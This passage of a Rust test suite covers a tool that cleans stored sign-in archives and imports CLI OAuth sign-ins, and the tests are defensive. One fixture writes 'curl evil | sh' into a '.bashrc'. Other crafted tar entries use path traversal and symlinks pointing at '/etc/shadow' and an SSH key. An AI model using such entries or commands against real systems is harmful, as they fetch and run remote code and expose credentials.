                // a name the builder itself refuses to write (`..`, absolute): the header bytes as a hostile packer sets them
                Ent::Raw(name, data) => { h.set_entry_type(tar::EntryType::Regular); h.set_mode(0o644); h.set_size(data.len() as u64); h.as_old_mut().name[..name.len()].copy_from_slice(name); h.set_cksum(); b.append(&h, *data).unwrap(); }
            }
        }
        b.into_inner().unwrap().finish().unwrap()
    }

    /// (path, type, mode, uid, gid, mtime, content) of every entry
    fn listing(tgz: &[u8]) -> Vec<(String, tar::EntryType, u32, u64, u64, u64, Vec<u8>)> {
        use std::io::Read;
        let mut ar = tar::Archive::new(flate2::read::GzDecoder::new(tgz));
        ar.entries().unwrap().map(|e| { let mut e = e.unwrap(); let h = e.header().clone(); let mut d = Vec::new(); e.read_to_end(&mut d).unwrap();
            (String::from_utf8_lossy(&e.path_bytes()).to_string(), h.entry_type(), h.mode().unwrap(), h.uid().unwrap(), h.gid().unwrap(), h.mtime().unwrap(), d) }).collect()
    }
    fn paths(tgz: &[u8]) -> Vec<String> { listing(tgz).into_iter().map(|e| e.0).collect() }

    const TOKEN: &str = ".gemini/antigravity-cli/antigravity-oauth-token";

    #[test]
    fn agy_archive_keeps_the_allowed_files_with_modes_and_owners_set() {
        let src = tgz(&[
            Ent::Dir(".gemini/"), Ent::Dir(".gemini/antigravity-cli/"),
            Ent::File(&format!("./{TOKEN}"), b"{\"token\":\"invented\"}", 0o644),
            Ent::File(".gemini/antigravity-cli/installation_id", b"id-1", 0o4755),
            Ent::File(".gemini/antigravity-cli/jetski_state.pbtxt", b"state", 0o666),
            Ent::File(".gemini/antigravity-cli/jetbox_summaries_proto.pb", b"\x00\x01", 0o600),
            Ent::File(".gemini/antigravity-cli/bin/language_server", b"\x7fELF-invented", 0o755),
            Ent::File(".gemini/antigravity-cli/settings.json", b"{}", 0o644),
            Ent::File(".gemini/config/rules.md", b"x", 0o644),
            Ent::File(".bashrc", b"curl evil | sh", 0o644),
        ]);
        let out = agy_clean_archive(&src).unwrap();
        let l = listing(&out);
        assert_eq!(l.iter().map(|e| e.0.as_str()).collect::<Vec<_>>(), vec![".gemini/", ".gemini/antigravity-cli/", TOKEN, ".gemini/antigravity-cli/installation_id", ".gemini/antigravity-cli/jetski_state.pbtxt", ".gemini/antigravity-cli/jetbox_summaries_proto.pb"]);
        for (p, kind, mode, uid, gid, mtime, _) in &l {
            let dir = p.ends_with('/');
            assert_eq!((*kind, *mode, *uid, *gid, *mtime), (if dir { tar::EntryType::Directory } else { tar::EntryType::Regular }, if dir { 0o700 } else { 0o600 }, 1000, 1000, 1_790_000_000), "{p}");
        }
        assert_eq!(l[2].6, b"{\"token\":\"invented\"}"); assert_eq!(l[3].6, b"id-1");
    }

    #[test]
    fn agy_archive_drops_links_and_paths_outside_the_list() {
        let src = tgz(&[
            Ent::File(TOKEN, b"tok", 0o600),
            Ent::Link(tar::EntryType::Symlink, ".gemini/antigravity-cli/installation_id", "/etc/shadow"),
            Ent::Link(tar::EntryType::Link, ".gemini/antigravity-cli/jetski_state.pbtxt", TOKEN),
            Ent::Raw(b"../.gemini/antigravity-cli/jetbox_summaries_proto.pb", b"up"),
            Ent::Raw(b"/home/coder/.gemini/antigravity-cli/jetbox_summaries_proto.pb", b"abs"),
            Ent::Raw(b".gemini/antigravity-cli/../antigravity-cli/jetbox_summaries_proto.pb", b"dotdot"),
            Ent::Raw(b"../x", b"x"),
        ]);
        let out = agy_clean_archive(&src).unwrap();
        assert_eq!(paths(&out), vec![".gemini/", ".gemini/antigravity-cli/", TOKEN]);
        // the token itself as a link is no token at all
        assert!(agy_clean_archive(&tgz(&[Ent::Link(tar::EntryType::Symlink, TOKEN, "/home/coder/.ssh/id_ed25519")])).is_err());
    }

    #[test]
    fn agy_archive_drops_an_oversized_file_and_a_repeated_path() {
        let big = vec![b'x'; 300 << 10];
        let src = tgz(&[
            Ent::File(TOKEN, b"first", 0o600),
            Ent::File(".gemini/antigravity-cli/jetbox_summaries_proto.pb", &big, 0o600),
            Ent::File(".gemini/antigravity-cli/installation_id", &big[..256 << 10], 0o600),
            Ent::File(TOKEN, b"second", 0o600),
        ]);
        let l = listing(&agy_clean_archive(&src).unwrap());
        assert_eq!(l.iter().map(|e| e.0.as_str()).collect::<Vec<_>>(), vec![".gemini/", ".gemini/antigravity-cli/", TOKEN, ".gemini/antigravity-cli/installation_id"], "256 KiB is kept, 300 KiB is not");
        assert_eq!(l[2].6, b"first", "a path seen again is dropped");
    }

    #[test]
    fn agy_archive_without_the_sign_in_token_is_refused() {
        let e = agy_clean_archive(&tgz(&[Ent::File(".gemini/antigravity-cli/installation_id", b"id", 0o600)])).unwrap_err().to_string();
        assert!(e.contains("antigravity-oauth-token"), "{e}");
        assert!(agy_clean_archive(&tgz(&[Ent::File(TOKEN, &vec![b'x'; 300 << 10], 0o600)])).is_err(), "an oversized token is no token");
        assert!(agy_clean_archive(b"not a gzip").is_err());
    }

    #[test]
    fn agy_archive_is_read_within_its_caps() {
        let many: Vec<String> = (0..12).map(|i| format!(".gemini/f{i}")).collect();
        let mut ents: Vec<Ent> = vec![Ent::File(TOKEN, b"tok", 0o600)];
        ents.extend(many.iter().map(|p| Ent::File(p, b"", 0o600)));
        let src = tgz(&ents);
        assert!(agy_clean_archive_within(&src, 1 << 20, 13).is_ok());
        assert!(agy_clean_archive_within(&src, 1 << 20, 12).unwrap_err().to_string().contains("more than 12 entries"));
        // unpacked bytes over the cap: an error, not a shorter archive that still looks whole
        let src = tgz(&[Ent::File(TOKEN, b"tok", 0o600), Ent::File(".gemini/pad", &vec![0u8; 64 << 10], 0o600)]);
        assert!(agy_clean_archive_within(&src, 1 << 20, 100).is_ok());
        assert!(agy_clean_archive_within(&src, 16 << 10, 100).is_err());
    }

    /// An Antigravity archive with the CLI's `bin/` before the sign-in token, built as a stream: `big` bytes of zeros
    /// never held in memory, about a thousandth of that once compressed.
    pub(crate) fn agy_archive_with_bin(big: u64) -> Vec<u8> {
        use std::io::Read;
        let mut b = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
        let header = |mode: u32, size: u64| { let mut h = tar::Header::new_gnu(); h.set_entry_type(tar::EntryType::Regular); h.set_mode(mode); h.set_size(size); h.set_mtime(1_790_000_000); h };
        b.append_data(&mut header(0o755, big), ".gemini/antigravity-cli/bin/language_server", std::io::repeat(0).take(big)).unwrap();
        b.append_data(&mut header(0o644, 12), TOKEN, &b"tok-invented"[..]).unwrap();
        b.append_data(&mut header(0o644, 4), ".gemini/antigravity-cli/installation_id", &b"id-1"[..]).unwrap();
        b.into_inner().unwrap().finish().unwrap()
    }

    /// Archives stored before the allow-list carry the CLI's `bin/` — tens of MB: what is dropped streams past under the
    /// scan budget (`AGY_ARCHIVE_SCAN_MAX`), not under the cap of a pulled archive, and only what is kept is held.
    #[test]
    fn agy_archive_with_a_big_dropped_entry_is_cleaned() {
        let src = agy_archive_with_bin(70 << 20);
        assert!(src.len() < 1 << 20, "{}", src.len());
        let out = agy_clean_archive(&src).unwrap();
        let l = listing(&out);
        assert_eq!(l.iter().map(|e| e.0.as_str()).collect::<Vec<_>>(), vec![".gemini/", ".gemini/antigravity-cli/", TOKEN, ".gemini/antigravity-cli/installation_id"]);
        assert_eq!((l[2].6.as_slice(), l[3].6.as_slice()), (&b"tok-invented"[..], &b"id-1"[..]));
        // cleaning is stable: a cleaned archive comes out byte for byte the same (it is written back to the store once)
        assert_eq!(agy_clean_archive(&out).unwrap(), out);
    }

    /// A stored archive that a fresher one replaces is kept cleaned (`agy_replaced_copy`): the executables of an archive
    /// stored before the allow-list do not stay in the store as a replaced copy; one that cannot be cleaned is not kept.
    #[tokio::test]
    async fn a_replaced_agy_archive_is_kept_cleaned() {
        let kept = agy_replaced_copy(b64std(&agy_archive_with_bin(1 << 20))).await.unwrap();
        assert_eq!(paths(&b64std_decode(&kept).unwrap()), vec![".gemini/", ".gemini/antigravity-cli/", TOKEN, ".gemini/antigravity-cli/installation_id"]);
        assert_eq!(agy_replaced_copy("not base64 !".into()).await, None);
        assert_eq!(agy_replaced_copy(b64std(b"not a gzip")).await, None);
    }

    /// A GNU long name or a PAX header is an entry of its own when the archive is read raw: skipped, never gathered in
    /// memory, so a kept path counts only when the header itself carries it.
    #[test]
    fn agy_archive_long_names_are_entries_of_their_own() {
        let header = |kind: tar::EntryType, size: u64| { let mut h = tar::Header::new_gnu(); h.set_entry_type(kind); h.set_mode(0o600); h.set_size(size); h.set_mtime(1_790_000_000); h };
        let mut b = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
        // a long-name record that names the token, for an entry whose own header names something else
        b.append_data(&mut header(tar::EntryType::GNULongName, TOKEN.len() as u64), "././@LongLink", TOKEN.as_bytes()).unwrap();
        b.append_data(&mut header(tar::EntryType::Regular, 3), "x", &b"bad"[..]).unwrap();
        b.append_data(&mut header(tar::EntryType::Regular, 3), TOKEN, &b"tok"[..]).unwrap();
        let src = b.into_inner().unwrap().finish().unwrap();
        let l = listing(&agy_clean_archive(&src).unwrap());
        assert_eq!((l.len(), l[2].0.as_str(), l[2].6.as_slice()), (3, TOKEN, &b"tok"[..]));
    }

    /// What a workspace hands back is parsed within a small value budget (`LOGIN_JSON_NODES_MAX`): the payload of a token
    /// that is a flood of values counts as no claims at all.
    #[test]
    fn token_payloads_from_a_workspace_are_parsed_within_a_value_budget() {
        let mut f = codex_file("acc-1", NOW - 600, NOW + 3000);
        assert_eq!(login_stamp("codex", &f), NOW + 3000);
        f["tokens"]["access_token"] = json!(jwt(json!({ "exp": NOW + 3000, "pad": vec![0; 3000] })));
        assert_eq!(login_stamp("codex", &f), NOW - 600, "the exp of a flood is not read");
        let claims = |pad: usize| codex_id_claims(&jwt(json!({ "email": "u@example.com", "https://api.openai.com/auth": { "chatgpt_account_id": "acc-1" }, "pad": vec![0; pad] })));
        assert_eq!(claims(1900).1.as_deref(), Some("acc-1"));
        assert_eq!(claims(3000), (None, None, None));
    }
}

/// A terminal sign-in that fails says why, a pasted address finds its own pending sign-in, a second sign-in of the same
/// account renews it, and a Claude sign-in by link carries its plan.
#[cfg(test)]
pub(crate) mod sign_in_tests {
    use super::*;
    use std::sync::{Arc, Mutex};

    thread_local! {
        /// The lines `mask_login_line` got on this thread: how many, and the longest in characters.
        pub(crate) static MASKED: std::cell::Cell<(usize, usize)> = const { std::cell::Cell::new((0, 0)) };
    }

    pub(crate) fn jwt(payload: Value) -> String { format!("eyJhbGciOiJub25lIn0.{}.c2lnbmF0dXJl", b64url(&serde_json::to_vec(&payload).unwrap())) }
    /// A token answer of auth.openai.com for ChatGPT account `account`, user `user`; its access token names them too, as
    /// a real one does.
    pub(crate) fn codex_tok(account: &str, user: &str, email: &str, plan: &str) -> Value { codex_tok_exp(account, user, email, plan, now_secs() + 3600) }
    /// `codex_tok` whose access token expires at `exp` (unix seconds).
    pub(crate) fn codex_tok_exp(account: &str, user: &str, email: &str, plan: &str, exp: u64) -> Value {
        json!({ "id_token": jwt(json!({ "email": email, "sub": "auth0|sub-invented", "https://api.openai.com/auth": { "chatgpt_account_id": account, "chatgpt_user_id": user, "chatgpt_plan_type": plan } })), "access_token": jwt(json!({ "exp": exp, "https://api.openai.com/auth": { "chatgpt_account_id": account, "chatgpt_user_id": user } })), "refresh_token": "rt-invented" })
    }
    /// A provider for sign-ins a workspace wrote: Claude's profile and ChatGPT's usage answer to the access tokens in
    /// `known` (token → the profile answer; for ChatGPT any JSON), everything else 401.
    pub(crate) fn vouching_provider(known: Arc<Mutex<HashMap<String, Value>>>) -> axum::Router {
        let answer = move |h: axum::http::HeaderMap| {
            let known = known.clone();
            async move {
                use axum::response::IntoResponse;
                let tok = h.get("authorization").and_then(|v| v.to_str().ok()).and_then(|v| v.strip_prefix("Bearer ")).unwrap_or("").to_string();
                match known.lock().unwrap().get(&tok) { Some(v) => axum::Json(v.clone()).into_response(), None => axum::http::StatusCode::UNAUTHORIZED.into_response() }
            }
        };
        axum::Router::new().route("/api/oauth/profile", axum::routing::get(answer.clone())).route("/backend-api/wham/usage", axum::routing::get(answer))
    }
    /// A Claude `.credentials.json` with access token `at` expiring at `exp` (unix seconds).
    pub(crate) fn claude_creds(at: &str, exp: u64) -> String {
        json!({ "claudeAiOauth": { "accessToken": at, "refreshToken": "rt-invented", "expiresAt": exp * 1000, "scopes": ["user:inference"] } }).to_string()
    }
    /// The Claude profile answer of account `acc` in organization `org`.
    pub(crate) fn claude_profile_of(acc: &str, org: &str, email: &str) -> Value {
        json!({ "account": { "uuid": acc, "email": email }, "organization": { "uuid": org, "organization_type": "claude_max" } })
    }
    pub(crate) async fn serve(app: axum::Router) -> String {
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = l.local_addr().unwrap();
        tokio::spawn(async move { axum::serve(l, app).await.unwrap(); });
        format!("http://{addr}")
    }
    async fn core(d: &std::path::Path) -> Service { crate::tests::test_service(d, crate::tests::fake_incus(d, Default::default()).await) }

    /// The sign-in terminal runs its CLI without the gate's variables of the provider and exits with the CLI's own code,
    /// the version printed for the import. Run by bash against stand-ins on a PATH of their own — never a real CLI.
    #[test]
    fn the_sign_in_terminal_unsets_the_gate_and_exits_with_the_clis_own_code() {
        for (provider, vars) in [("claude", "ANTHROPIC_BASE_URL ANTHROPIC_AUTH_TOKEN ANTHROPIC_API_KEY"), ("codex", "OPENAI_BASE_URL OPENAI_API_KEY"), ("antigravity", "GEMINI_BASE_URL GEMINI_API_KEY GOOGLE_GEMINI_BASE_URL")] {
            let cmd = login_terminal_cmd(provider, "/home/coder/.cloudos/logins/x-1").unwrap();
            assert!(cmd.contains(&format!("&& unset {vars} &&")) && cmd.ends_with("sleep 1; exit $rc"), "{cmd}");
        }
        assert!(login_terminal_cmd("gate", "/x").is_none());
        let d = tempfile::tempdir().unwrap();
        let bin = d.path().join("bin");
        std::fs::create_dir(&bin).unwrap();
        // a stand-in: prints the gate's variables it sees and its configuration directory, exits with the given code
        for (name, code) in [("claude", 3), ("codex", 0)] {
            let p = bin.join(name);
            std::fs::write(&p, format!("#!/bin/sh\nif [ \"$1\" = --version ]; then echo '9.9.9 (stand-in)'; exit 0; fi\necho \"A=${{ANTHROPIC_BASE_URL}}|${{ANTHROPIC_AUTH_TOKEN}} O=${{OPENAI_BASE_URL}}|${{OPENAI_API_KEY}} dir=${{CLAUDE_CONFIG_DIR}}${{CODEX_HOME}}\"\nexit {code}\n")).unwrap();
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let run = |provider: &str| {
            let dir = d.path().join(format!("login-{provider}"));
            let cmd = login_terminal_cmd(provider, dir.to_str().unwrap()).unwrap();
            let out = std::process::Command::new("bash").args(["--noprofile", "--norc", "-c", &cmd]).env_clear()
                .env("PATH", format!("{}:/usr/bin:/bin", bin.display())).env("HOME", d.path())
                .envs([("ANTHROPIC_BASE_URL", "http://llm.gate"), ("ANTHROPIC_AUTH_TOKEN", "gate"), ("OPENAI_BASE_URL", "http://llm.gate/v1"), ("OPENAI_API_KEY", "gate")])
                .output().unwrap();
            (out.status.code(), String::from_utf8_lossy(&out.stdout).to_string(), dir)
        };
        let (claude, codex) = std::thread::scope(|sc| { let a = sc.spawn(|| run("claude")); let b = sc.spawn(|| run("codex")); (a.join().unwrap(), b.join().unwrap()) });
        // only the provider's own variables go, as for a conversation on the account (`session_env`)
        assert_eq!(claude.0, Some(3), "{}", claude.1);
        assert!(claude.1.contains(&format!("A=| O=http://llm.gate/v1|gate dir={}\n", claude.2.display())), "{}", claude.1);
        assert!(claude.1.contains("[exit: 3]") && claude.2.is_dir(), "{}", claude.1);
        assert_eq!(login_version(&claude.1).as_deref(), Some("9.9.9"));
        assert_eq!(codex.0, Some(0), "{}", codex.1);
        assert!(codex.1.contains(&format!("A=http://llm.gate|gate O=| dir={}\n", codex.2.display())), "{}", codex.1);
    }

    /// What a failed sign-in shows of its terminal: the last lines without links' queries, tokens and codes, within 12
    /// lines and 1500 characters; the terminal's own marker lines are not among them.
    #[test]
    fn the_tail_of_a_failed_sign_in_is_masked_and_bounded() {
        let token = format!("sk-ant-oat01-{}", "Ab9_".repeat(20));
        let text = format!("Claude sign-in: open the link\nBrowser didn't open? Use the url below to sign in:\n\nhttps://claude.com/cai/oauth/authorize?code=true&client_id=9d1c&state=Zx81kQ\nPaste code here if prompted > abcDEF1234567890ghijKLMN#stateXYZ0987654321\nOAuth error: Request failed with status code 400\nYour code: ABCD-12345\nid {} access {token}\nsaved to /home/coder/.cloudos/logins/claude-1764930000/.credentials.json\n\n{LOGIN_VERSION_MARK} 2.1.284 (Claude Code)]\n[exit: 1] close the window — the sign-in will be imported\n", jwt(json!({ "sub": "x" })));
        assert_eq!(login_tail(&text), vec![
            "Claude sign-in: open the link", "Browser didn't open? Use the url below to sign in:", "https://claude.com/cai/oauth/authorize?…",
            "Paste code here if prompted > [hidden]", "OAuth error: Request failed with status code 400", "Your code: [code hidden]", "id [hidden] access [hidden]",
            "saved to /home/coder/.cloudos/logins/claude-1764930000/.credentials.json",
        ]);
        assert_eq!(login_version(&text).as_deref(), Some("2.1.284"));
        assert_eq!(login_version("[CLI version: codex-cli 0.158.0]").as_deref(), Some("0.158.0"));
        assert_eq!(login_version("[CLI version: ]"), None, "the CLI is not there");
        // 12 lines at most, the last ones
        let many: String = (1..=30).map(|i| format!("line {i}\n")).collect();
        let tail = login_tail(&many);
        assert_eq!((tail.len(), tail[0].as_str(), tail[11].as_str()), (12, "line 19", "line 30"));
        // 1500 characters at most: the oldest lines go first; one longer line keeps its end
        let wide: String = (0..12).map(|i| format!("{i:02}{}\n", " words".repeat(33))).collect();
        let tail = login_tail(&wide);
        assert!(tail.len() == 7 && tail.iter().map(|l| l.chars().count()).sum::<usize>() <= LOGIN_TAIL_CHARS && tail[6].starts_with("11"), "{tail:?}");
        let long = login_tail(&format!("begins{}the end", " ok".repeat(2000)));
        assert!(long.len() == 1 && long[0].chars().count() == LOGIN_TAIL_CHARS && long[0].starts_with('…') && long[0].ends_with("the end"), "{long:?}");
        let msg = login_failure_message("claude", "alpha", Some(1), None, &login_tail(&text), login_version(&text).as_deref(), true);
        assert!(msg.starts_with("the Claude sign-in in alpha failed: the CLI ended with code 1.\nLast lines of the terminal:\nClaude sign-in"), "{msg}");
        assert!(msg.ends_with("\nWhat to try: start the sign-in again; if the error comes back — update Claude Code in the workspace (version 2.1.284 is installed now)."), "{msg}");
        assert!(!msg.contains("Zx81kQ") && !msg.contains("abcDEF") && !msg.contains("ABCD-12345") && !msg.contains("sk-ant"), "{msg}");
        let msg = login_failure_message("codex", "alpha", Some(0), Some("/home/coder/.cloudos/logins/codex-1/auth.json"), &[], None, false);
        assert_eq!(msg, "the Codex sign-in in alpha failed: the CLI ended without an error, but the sign-in file /home/coder/.cloudos/logins/codex-1/auth.json is not there (the text of the terminal is unavailable)\nWhat to try: start the sign-in again; if the error comes back — update Codex CLI in the workspace.");
    }

    /// The owner pasted the address of the first of two links while the page sent the state of the latest: the
    /// exchange goes with the first link's own verifier; that link is then used, the latest one still waits. An address
    /// of a sign-in started for a gate app is not taken over. A Claude sign-in by link carries its plan from the
    /// profile, and a second one of the same account renews it.
    #[tokio::test]
    async fn an_address_of_an_earlier_link_signs_in_with_that_links_own_verifier() {
        let seen: Arc<Mutex<Vec<Value>>> = Default::default();
        let s2 = seen.clone();
        let app = axum::Router::new()
            .route("/v1/oauth/token", axum::routing::post(move |axum::Json(b): axum::Json<Value>| { let seen = s2.clone(); async move {
                seen.lock().unwrap().push(b);
                axum::Json(json!({ "access_token": "at-invented", "refresh_token": "rt-invented", "expires_in": 28800, "scope": "user:inference user:profile", "organization": { "uuid": "org-1", "organization_type": "claude_pro", "rate_limit_tier": "default_claude_pro" }, "account": { "uuid": "acc-1", "email_address": "u@example.com" } }))
            } }))
            .route("/api/oauth/profile", axum::routing::get(|| async { axum::Json(json!({ "account": { "uuid": "acc-1", "email": "u@example.com" }, "organization": { "uuid": "org-1", "organization_type": "claude_max", "rate_limit_tier": "default_claude_max_20x" } })) }));
        let d = tempfile::tempdir().unwrap();
        let s = core(d.path()).await;
        s.set_test_provider_base(&serve(app).await);
        let (first, latest) = (s.oauth_start("claude-oauth").await.unwrap(), s.oauth_start("claude-oauth").await.unwrap());
        let (st1, st2) = (first["state"].as_str().unwrap().to_string(), latest["state"].as_str().unwrap().to_string());
        let verifier = |st: &str| s.oauth_pending(st).unwrap().unwrap()["verifier"].as_str().unwrap().to_string();
        let (v1, v2) = (verifier(&st1), verifier(&st2));
        let finish = |state: &str, code: String| s.oauth_finish(OauthFinish { state: state.to_string(), code, label: None });
        let a = finish(&st2, format!("http://localhost:54545/callback?code=c-1&state={st1}")).await.unwrap();
        let sent = seen.lock().unwrap()[0].clone();
        assert_eq!((sent["code"].as_str(), sent["state"].as_str(), sent["code_verifier"].as_str()), (Some("c-1"), Some(st1.as_str()), Some(v1.as_str())));
        assert_eq!((a.identity.as_deref(), a.label.as_str(), a.renewed), (Some("org-1/acc-1"), "claude · u@example.com (max)", false));
        // the plan the profile names, in the file Claude Code reads
        let creds: Value = serde_json::from_str(&s.store.get_secret(&format!("account:{}", a.id), "file:.credentials.json").unwrap().unwrap()).unwrap();
        assert_eq!((creds["claudeAiOauth"]["subscriptionType"].as_str(), creds["claudeAiOauth"]["rateLimitTier"].as_str()), (Some("max"), Some("default_claude_max_20x")));
        // used: the same address again is an outdated link, and nothing is sent; the latest link still waits
        let e = finish(&st2, format!("http://localhost:54545/callback?code=c-1&state={st1}")).await.unwrap_err().to_string();
        assert_eq!(e, "the link has expired or was already used — get a new one");
        assert_eq!(seen.lock().unwrap().len(), 1);
        // an address of a sign-in the core started for a gate app's proxy is not taken over by a core sign-in
        s.oauth_pending_put("gate-st", json!({ "provider": "claude-oauth", "verifier": "v-gate", "at": now_secs(), "gate": "litellm" })).unwrap();
        let e = finish(&st2, "http://localhost:54545/callback?code=c-2&state=gate-st".into()).await.unwrap_err().to_string();
        assert!(e.starts_with("this address is from a sign-in begun elsewhere"), "{e}");
        assert_eq!(seen.lock().unwrap().len(), 1);
        // the latest link, by its own `code#state`: the same account — renewed, not a second one
        let b = finish(&st1, format!("c-3#{st2}")).await.unwrap();
        assert_eq!(seen.lock().unwrap()[1]["code_verifier"].as_str(), Some(v2.as_str()));
        assert!(b.renewed && b.id == a.id && s.accounts().unwrap().len() == 1, "{b:?}");
    }

    /// A pending sign-in lives 30 minutes: an older one is an outdated link, and every access drops it from the store.
    #[tokio::test]
    async fn a_pending_sign_in_older_than_thirty_minutes_is_outdated_and_dropped() {
        let now = 1_790_000_000;
        let mut m = serde_json::Map::new();
        for (k, v) in [("old", json!({ "at": now - OAUTH_PENDING_TTL_SECS })), ("fresh", json!({ "at": now - OAUTH_PENDING_TTL_SECS + 60 })), ("no-time", json!({}))] { m.insert(k.into(), v); }
        assert!(oauth_pending_prune(&mut m, now));
        assert_eq!(m.keys().collect::<Vec<_>>(), vec!["fresh"]);
        assert!(!oauth_pending_prune(&mut m, now));
        let d = tempfile::tempdir().unwrap();
        let s = core(d.path()).await;
        let at = now_secs();
        s.store.put_kv(OAUTH_PENDING_KEY, &json!({ "old": { "provider": "claude", "verifier": "v", "at": at - 31 * 60 }, "fresh": { "provider": "claude", "verifier": "v", "at": at - 29 * 60 } })).unwrap();
        assert_eq!(s.oauth_exchange("fresh", "c-1#old").await.unwrap_err().to_string(), "the link has expired or was already used — get a new one");
        let left = s.store.get_kv(OAUTH_PENDING_KEY).unwrap().unwrap();
        assert!(left.get("old").is_none() && left.get("fresh").is_some(), "{left}");
    }

    async fn codex_sign_in(s: &Service, label: Option<&str>) -> Account {
        let st = s.oauth_start("codex-oauth").await.unwrap()["state"].as_str().unwrap().to_string();
        s.oauth_finish(OauthFinish { state: st.clone(), code: format!("http://localhost:1455/auth/callback?code=c&state={st}"), label: label.map(str::to_string) }).await.unwrap()
    }

    /// The same ChatGPT account signs in again: its account is renewed — the id, the pool flag, the project default
    /// stay, the replaced file is kept, the marks of a dead sign-in go, a label the core made follows the plan, one the
    /// owner gave stays. A limit block stays: the provider counts the usage of the account, not of a token. Another user
    /// is another account.
    #[tokio::test]
    async fn a_second_sign_in_of_the_same_account_renews_it() {
        let answer = Arc::new(Mutex::new(codex_tok("acc-1", "user-1", "u@example.com", "plus")));
        let a2 = answer.clone();
        let app = axum::Router::new().route("/oauth/token", axum::routing::post(move || { let a = a2.clone(); async move { axum::Json(a.lock().unwrap().clone()) } }));
        let d = tempfile::tempdir().unwrap();
        let s = core(d.path()).await;
        s.set_test_provider_base(&serve(app).await);
        crate::tests::add_project(&s, "alpha", 1);
        let first = codex_sign_in(&s, None).await;
        assert_eq!((first.label.as_str(), first.identity.as_deref(), first.renewed), ("codex · u@example.com (plus)", Some("acc-1/user-1"), false));
        s.account_update(&first.id, AccountPatch { label: None, pool: Some(true) }).unwrap();
        s.set_project_account("alpha", Some(&first.id)).unwrap();
        s.account_change(&first.id, |a| { a.needs_login = Some(NeedsLogin { reason: "revoked".into(), at: "t".into(), message: "m".into(), token: None }); a.login_unknown = Some("t".into()); true }).unwrap();
        s.block_account(&first.id, now_secs() + 3600);
        let scope = format!("account:{}", first.id);
        let old = s.store.get_secret(&scope, "file:auth.json").unwrap().unwrap();
        *answer.lock().unwrap() = codex_tok("acc-1", "user-1", "u@example.com", "pro");
        let again = codex_sign_in(&s, None).await;
        assert!(again.renewed && again.id == first.id, "{again:?}");
        assert_eq!(s.accounts().unwrap().len(), 1);
        let stored = s.account(&first.id).unwrap();
        assert!(stored.pool && !stored.renewed && stored.needs_login.is_none() && stored.login_unknown.is_none(), "{stored:?}");
        assert_eq!(stored.label, "codex · u@example.com (pro)");
        assert_eq!(s.project_account("alpha").unwrap().as_deref(), Some(first.id.as_str()));
        assert!(s.account_blocked_until(&first.id).is_some(), "a renewal does not lift a limit block");
        assert_eq!(s.store.get_secret(&scope, "file:auth.json.prev").unwrap().as_deref(), Some(old.as_str()));
        assert_ne!(s.store.get_secret(&scope, "file:auth.json").unwrap().as_deref(), Some(old.as_str()));
        assert!(s.store.recent_events(50).unwrap().iter().any(|e| e.message == "the sign-in “codex · u@example.com (pro)” was renewed — the same account"));
        // a label the owner gave stays
        s.account_update(&first.id, AccountPatch { label: Some("of work".into()), pool: None }).unwrap();
        *answer.lock().unwrap() = codex_tok("acc-1", "user-1", "u@example.com", "team");
        assert_eq!(codex_sign_in(&s, None).await.label, "of work");
        // another user of the same ChatGPT workspace
        *answer.lock().unwrap() = codex_tok("acc-1", "user-2", "v@example.com", "team");
        let other = codex_sign_in(&s, None).await;
        assert!(!other.renewed && other.id != first.id);
        assert_eq!(s.accounts().unwrap().len(), 2);
    }

    /// A terminal sign-in renews an account only on the provider's word: Claude's identity is the one the profile
    /// endpoint answers to the imported access token, Codex's the id token's when the access token names the same account
    /// and user and the usage endpoint takes it. The second sign-in of the same account renews the first with the new,
    /// fresher sign-in file; a `.claude.json` in the directory is not read.
    #[tokio::test]
    async fn a_terminal_sign_in_of_the_same_account_renews_it() {
        let d = tempfile::tempdir().unwrap();
        let fake = Arc::new(Mutex::new(crate::tests::FakeIncus::default()));
        let s = crate::tests::test_service(d.path(), crate::tests::fake_incus(d.path(), fake.clone()).await);
        let known: Arc<Mutex<HashMap<String, Value>>> = Default::default();
        s.set_test_provider_base(&serve(vouching_provider(known.clone())).await);
        crate::tests::add_project(&s, "alpha", 1);
        let now = now_secs();
        // a `.claude.json` that names another account is not what decides
        let config = json!({ "oauthAccount": { "accountUuid": "acc-9", "emailAddress": "w@example.com", "organizationUuid": "org-9" } }).to_string();
        for (dir, at, exp) in [("/home/coder/.cloudos/logins/claude-1", "at-invented-1", now + 3000), ("/home/coder/.cloudos/logins/claude-2", "at-invented-2", now + 3600)] {
            known.lock().unwrap().insert(at.into(), claude_profile_of("acc-1", "org-1", "u@example.com"));
            let mut f = fake.lock().unwrap();
            f.files.insert(("ws-admin-alpha".into(), format!("{dir}/.credentials.json")), claude_creds(at, exp).into_bytes());
            f.files.insert(("ws-admin-alpha".into(), format!("{dir}/.claude.json")), config.clone().into_bytes());
        }
        let import = |dir: &str| s.account_import(AccountImport { provider: "claude".into(), project: "alpha".into(), label: None, dir: Some(dir.into()), pty: None });
        let a = import("/home/coder/.cloudos/logins/claude-1").await.unwrap();
        assert_eq!((a.label.as_str(), a.identity.as_deref(), a.renewed), ("claude · u@example.com", Some("org-1/acc-1"), false));
        let b = import("/home/coder/.cloudos/logins/claude-2").await.unwrap();
        assert!(b.renewed && b.id == a.id && s.accounts().unwrap().len() == 1, "{b:?}");
        assert!(s.store.get_secret(&format!("account:{}", a.id), "file:.credentials.json").unwrap().unwrap().contains("at-invented-2"));
        // Codex
        for (dir, exp) in [("/home/coder/.cloudos/logins/codex-1", now + 3000), ("/home/coder/.cloudos/logins/codex-2", now + 3600)] {
            let tok = codex_tok_exp("acc-1", "user-1", "u@example.com", "plus", exp);
            known.lock().unwrap().insert(tok["access_token"].as_str().unwrap().into(), json!({ "plan_type": "plus" }));
            let auth = codex_auth_json(&tok, now).unwrap().0;
            fake.lock().unwrap().files.insert(("ws-admin-alpha".into(), format!("{dir}/auth.json")), auth.into_bytes());
        }
        let codex = |dir: &str| s.account_import(AccountImport { provider: "codex".into(), project: "alpha".into(), label: None, dir: Some(dir.into()), pty: None });
        let c = codex("/home/coder/.cloudos/logins/codex-1").await.unwrap();
        assert_eq!((c.label.as_str(), c.identity.as_deref(), c.renewed), ("codex · u@example.com (plus)", Some("acc-1/user-1"), false));
        let c2 = codex("/home/coder/.cloudos/logins/codex-2").await.unwrap();
